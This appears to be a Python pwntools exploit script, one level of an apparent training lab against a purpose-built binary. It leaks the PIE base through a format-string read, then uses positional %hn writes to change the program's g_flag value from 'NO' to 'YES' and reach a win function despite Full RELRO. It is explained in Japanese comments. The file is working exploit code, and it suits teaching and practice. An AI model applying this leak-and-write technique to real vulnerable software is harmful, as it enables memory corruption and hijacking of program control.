# -*- coding: utf-8 -*-
"""書式文字列の「書き込み」側。Full RELRO でもアプリのデータは書ける（x64）。

aarch64 の Lv12（戻り先を `%hn` で壊す）と対の段階。x64 では Full RELRO で GOT が
書けないので、題材が自分で見ている `g_flag` を "NO" → "YES" に書き換えて `win` に届く。

    g_flag の下位 2 バイト = 0x4559 ("YE")、+2 = 0x0053 ("S\0")

`%hn` は「その時点までの出力バイト数」を 2 バイトで書くので、小さい値（+2 の 0x53 = 83）を
先に、大きい値（0x4559 = 17753）を後に置く。順序を逆にすると値が巻き戻らない。

ポインタは buf+64 に 2 本並べる（6 番目の引数が buf+0 なので 64/8 + 6 = 14 番と 15 番）。
`scanf("%s")` は NUL を普通のバイトとして書くので、アドレスの 0x00 では切れない
（切れるのは空白バイトだけ）。printf 側はポインタの最初の NUL で止まるが、書式は
すでに解釈済みなので影響しない。
"""
from pwn import ELF, p64

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

BIN = "hello_fmt_write"
MAIN_IDX = 45            # PIE + main
PTR_OFF = 64             # ポインタを置くオフセット → 14 番 / 15 番の引数
WS = set(b"\t\n\x0b\x0c\r ")
LOW = 0x4559             # "YE"（リトルエンディアン）
HIGH = 0x0053            # "S\0"


def build_payload(flag: int) -> bytes:
    fmt = b"%83c%15$hn" + b"%" + str(LOW - 83).encode() + b"c%14$hn"
    return fmt + b"A" * (PTR_OFF - len(fmt)) + p64(flag) + p64(flag + 2)


def run() -> bool:
    elf = ELF(binary(BIN), checksec=False)

    for attempt in range(1, 6):
        io = spawn(BIN, no_aslr=False)
        io.sendline(b"%" + str(MAIN_IDX).encode() + b"$p")
        line = io.recvline(timeout=3).decode(errors="replace").strip()
        try:
            leak = int(line, 16)
        except ValueError:
            io.close()
            continue
        base = leak - elf.symbols["main"]
        if base & 0xFFF or base == 0:
            log.info(f"{attempt}: PIE のリークがずれた（{line}）")
            io.close()
            continue

        flag = base + elf.symbols["g_flag"]
        payload = build_payload(flag)
        if len(payload) > 256 or any(b in WS for b in payload):
            log.info(f"{attempt}: ペイロードが撃てない（{len(payload)} バイト）")
            io.close()
            continue

        log.success(f"PIE={base:#x} g_flag={flag:#x}（{attempt} 回目、{len(payload)} バイト）")
        io.sendline(payload)
        out = io.recvall(timeout=8)
        rc = io.poll()
        io.close()
        if b"PWNED_X64_LV12" in out:
            log.success(f'"NO" → "YES" に書き換えて win に到達（GOT は Full RELRO で不可）')
            print(stage_marker(12))
            return True
        log.info(f"{attempt}: 届かず（exit {rc}）")

    log.failure("g_flag を書き換えられなかった")
    return False
